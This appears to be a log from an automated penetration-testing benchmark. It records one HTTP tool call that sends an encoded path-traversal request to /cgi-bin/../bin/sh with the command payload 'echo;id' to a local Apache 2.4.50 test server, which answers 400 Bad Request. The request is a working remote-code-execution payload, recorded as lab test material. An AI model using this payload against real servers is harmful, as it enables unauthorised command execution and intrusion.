# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Call ID**: 3ETZ0bWM7wVieJrMGT2Cs3KgfWE

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: uid
method: POST
packet: |-
    POST /cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh HTTP/1.1
    Host: 127.0.0.1:32835
    Content-Type: application/x-www-form-urlencoded
    Connection: close

    echo;id
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32835/cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh (https=false)
[info] request packet (169 bytes):
POST /cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh HTTP/1.1
Host: 127.0.0.1:32835
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 7

echo;id
[info] remote 127.0.0.1:32835 is open
[info] dns: 174ns, connect: 324.972µs, server: 664.939µs, total: 1.49435ms
[info] response: HTTP/1.1 400 Bad Request (body size: 226)
[info] request packet [size:169] saved to /home/djx/yakit-projects/temp/http-request-1004157285.txt
[info] response packet [size:406] saved to /home/djx/yakit-projects/temp/http-response-2538839788.txt
[info] response packet (406 bytes):
HTTP/1.1 400 Bad Request
Date: Sun, 31 May 2026 05:11:37 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 226

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
</body></html>

[info] searching keyword pattern: uid
``````````

## STDERR

(empty)
